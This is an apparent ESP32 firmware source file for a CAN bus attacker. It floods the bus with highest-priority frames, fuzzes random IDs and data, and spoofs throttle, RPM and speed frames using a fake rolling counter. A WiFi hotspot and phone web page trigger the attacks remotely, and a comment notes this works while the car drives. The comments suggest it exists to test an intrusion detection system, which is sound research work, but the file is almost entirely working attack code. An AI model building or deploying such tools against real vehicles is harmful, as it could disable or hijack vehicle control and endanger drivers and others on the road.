/*
  ESP32 attacker - DoS, Fuzzy and Spoofing on the CAN bus
  Transceiver: SN65HVD230, built-in TWAI controller (no MCP2515 needed)

  Serial commands (115200 baud, "No line ending"):
    0 = stop (listen only)
    1 = DoS      : flood ID 0x000 (highest priority) as fast as possible
    2 = Fuzzy    : random ID + random data, every FUZZY_PERIOD_MS
    3 = Spoofing : fake 0x100 (throttle/RPM/speed) frames, every SPOOF_PERIOD_MS,
                   with the attacker's OWN counter -> breaks the real ECU's
                   rolling-counter sequence, which CanBus.cpp already detects
    h = print this help again

  Every 500 ms it also prints a status line: mode, frames sent, send
  errors, and the bus state (0 = running).

  DEBUG: a boot counter stored in RTC memory survives a watchdog reset
  (only a full power-cycle or the EN button resets it to 0). If the board
  is silently rebooting under a flood, you'll see a fresh
  "========== BOOT #n ==========" line appear even mid-flood.
*/

#include "driver/twai.h"
#include <WiFi.h>
#include <WebServer.h>

// ---------------- Wireless control (phone, no app, no internet) ----------------
// The attacker hosts its own WiFi hotspot. Connect a phone to it and open
// http://192.168.4.1 to pick the attack with buttons - no USB cable needed,
// so you can trigger attacks while the car drives around.
const char *AP_SSID = "CAR-ATTACKER";
const char *AP_PASS = "attack1234";   // min 8 chars; change if you like
WebServer server(80);

// ---------------- Debug: survives watchdog reset, not power loss ----------------
RTC_DATA_ATTR int bootCount = 0;

// ---------------- Pins ----------------
// Safe on ESP32-S3 (incl. N16R8): GPIO4/5 are free. Do NOT use GPIO26-37 on the
// S3 - those are the internal flash / octal PSRAM pins.
// Wire the SN65HVD230: 3V3->3V3, GND->GND, Rs->GND, TX->this TX_GPIO, RX->this RX_GPIO.
#define TX_GPIO GPIO_NUM_4
#define RX_GPIO GPIO_NUM_5

// ---------------- Attack timing (tune as needed) ----------------
const unsigned long FUZZY_PERIOD_MS = 2;    // ~1-5 ms between fuzzy frames
const unsigned long SPOOF_PERIOD_MS = 8;    // ~5-10 ms, faster than the real ECU's 20 ms

// ---------------- Known IDs (must match the ECU) ----------------
const uint32_t ID_THROTTLE = 0x100;

// ---------------- State ----------------
enum Mode { MODE_IDLE = 0, MODE_DOS = 1, MODE_FUZZY = 2, MODE_SPOOF = 3 };
Mode mode = MODE_IDLE;

unsigned long txCount = 0, txErrors = 0, rxCount = 0;
unsigned long lastFuzzy = 0, lastSpoof = 0, lastStatus = 0;
uint8_t spoofCounter = 0;   // deliberately NOT synced with the real ECU's counter

void printHelp() {
  Serial.println("Commands: 0=stop  1=DoS  2=Fuzzy  3=Spoofing  h=help");
}

// ---------------- Web page (phone control) ----------------
static const char *MODE_NAMES[] = {"IDLE", "DoS", "Fuzzy", "Spoofing"};

String pageHtml() {
  String h = F("<!doctype html><html><head><meta charset='utf-8'>"
               "<meta name='viewport' content='width=device-width,initial-scale=1'>"
               "<meta http-equiv='refresh' content='2'><title>CAN Attacker</title><style>"
               "body{font-family:sans-serif;background:#0f1b33;color:#fff;text-align:center;padding:18px;margin:0}"
               "h2{margin:6px 0 2px}.cur{font-size:18px;margin:12px}"
               "a{display:block;margin:12px auto;max-width:340px;padding:20px;border-radius:14px;"
               "font-size:22px;font-weight:bold;text-decoration:none;color:#fff}"
               ".dos{background:#ef4444}.fz{background:#f59e0b}.sp{background:#3b82f6}.st{background:#10b981}</style>"
               "</head><body><h2>CAN Attacker</h2><div class='cur'>Mode : <b>");
  h += MODE_NAMES[mode];
  h += F("</b></div>"
         "<a class='dos' href='/set?m=1'>DoS (flood)</a>"
         "<a class='fz' href='/set?m=2'>Fuzzy</a>"
         "<a class='sp' href='/set?m=3'>Spoofing</a>"
         "<a class='st' href='/set?m=0'>STOP</a>"
         "</body></html>");
  return h;
}

void handleRoot() { server.send(200, "text/html", pageHtml()); }

void handleSet() {
  if (server.hasArg("m")) {
    int m = server.arg("m").toInt();
    if (m >= 0 && m <= 3) { mode = (Mode)m; Serial.printf("Web -> Mode: %s\n", MODE_NAMES[mode]); }
  }
  server.sendHeader("Location", "/");
  server.send(303);                 // redirect back to the page
}

void setup() {
  Serial.begin(115200);
  delay(300);

  bootCount++;
  Serial.printf("\n\n========== BOOT #%d ==========\n\n", bootCount);

  twai_general_config_t g = TWAI_GENERAL_CONFIG_DEFAULT(TX_GPIO, RX_GPIO, TWAI_MODE_NORMAL);
  twai_timing_config_t  t = TWAI_TIMING_CONFIG_500KBITS();
  twai_filter_config_t  f = TWAI_FILTER_CONFIG_ACCEPT_ALL();

  if (twai_driver_install(&g, &t, &f) == ESP_OK) {
    Serial.println("TWAI driver installed");
  } else {
    Serial.println("TWAI driver install FAILED");
    while (1);
  }
  if (twai_start() == ESP_OK) {
    Serial.println("TWAI started - attacker ready (currently IDLE)");
  } else {
    Serial.println("TWAI start FAILED");
    while (1);
  }

  // Start the WiFi hotspot + web control
  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS);
  Serial.printf("WiFi hotspot: \"%s\"  pass: \"%s\"\n", AP_SSID, AP_PASS);
  Serial.print("Open this on your phone: http://");
  Serial.println(WiFi.softAPIP());   // default 192.168.4.1
  server.on("/", handleRoot);
  server.on("/set", handleSet);
  server.begin();

  printHelp();
}

bool sendFrame(uint32_t id, uint8_t *data, uint8_t len) {
  twai_message_t msg = {};
  msg.identifier = id;
  msg.data_length_code = len;
  msg.extd = 0;
  msg.rtr = 0;
  for (uint8_t i = 0; i < len; i++) msg.data[i] = data[i];

  if (twai_transmit(&msg, 0) == ESP_OK) {   // 0 = don't block
    txCount++;
    return true;
  } else {
    txErrors++;
    return false;
  }
}

void doDoS() {
  // ID 0x000 always wins arbitration, so it starves every other frame on the bus.
  uint8_t data[8] = {0, 0, 0, 0, 0, 0, 0, 0};
  sendFrame(0x000, data, 8);
  // Yield to the idle task so the Task Watchdog doesn't reset the board.
  // This costs essentially nothing in flood rate.
  yield();
}

void doFuzzy() {
  if (millis() - lastFuzzy < FUZZY_PERIOD_MS) return;
  lastFuzzy = millis();

  uint32_t id = random(0, 0x7FF + 1);     // full standard 11-bit range
  uint8_t len = random(1, 9);             // 1 to 8 bytes
  uint8_t data[8];
  for (uint8_t i = 0; i < len; i++) data[i] = random(0, 256);

  sendFrame(id, data, len);
}

void doSpoof() {
  if (millis() - lastSpoof < SPOOF_PERIOD_MS) return;
  lastSpoof = millis();

  // Looks like a normal throttle frame, but the values and the counter are fake.
  uint16_t fakeRpm = 6000;
  uint8_t data[8] = {0};
  data[0] = 100;                 // fake throttle 100%
  data[1] = fakeRpm >> 8;
  data[2] = fakeRpm & 0xFF;
  data[3] = 120;                 // fake speed
  data[7] = spoofCounter++;      // own counter, unrelated to the real ECU's -> counterErrors on the IDS

  sendFrame(ID_THROTTLE, data, 8);
}

void drainReceive() {
  twai_message_t msg;
  while (twai_receive(&msg, 0) == ESP_OK) rxCount++;   // just drain, don't need the content here
}

void handleSerial() {
  while (Serial.available()) {
    char c = Serial.read();
    switch (c) {
      case '0': mode = MODE_IDLE;  Serial.println("Mode: IDLE");      break;
      case '1': mode = MODE_DOS;   Serial.println("Mode: DoS");       break;
      case '2': mode = MODE_FUZZY; Serial.println("Mode: Fuzzy");     break;
      case '3': mode = MODE_SPOOF; Serial.println("Mode: Spoofing");  break;
      case 'h': printHelp(); break;
      default: break;   // ignore newline/whitespace
    }
  }
}

void loop() {
  yield();   // extra safety margin for the watchdog, cheap regardless of mode
  server.handleClient();   // phone web control
  handleSerial();
  drainReceive();

  switch (mode) {
    case MODE_DOS:   doDoS();   break;
    case MODE_FUZZY: doFuzzy(); break;
    case MODE_SPOOF: doSpoof(); break;
    default: break;   // idle: nothing sent
  }

  if (millis() - lastStatus >= 500) {
    lastStatus = millis();
    twai_status_info_t st;
    twai_get_status_info(&st);

    static const char *names[] = {"IDLE", "DoS", "Fuzzy", "Spoofing"};
    Serial.print("mode=");       Serial.print(names[mode]);
    Serial.print("  tx=");       Serial.print(txCount);
    Serial.print("  txErr=");    Serial.print(txErrors);
    Serial.print("  rx=");       Serial.print(rxCount);
    Serial.print("  busState="); Serial.println(st.state);   // 0 = running
  }
}
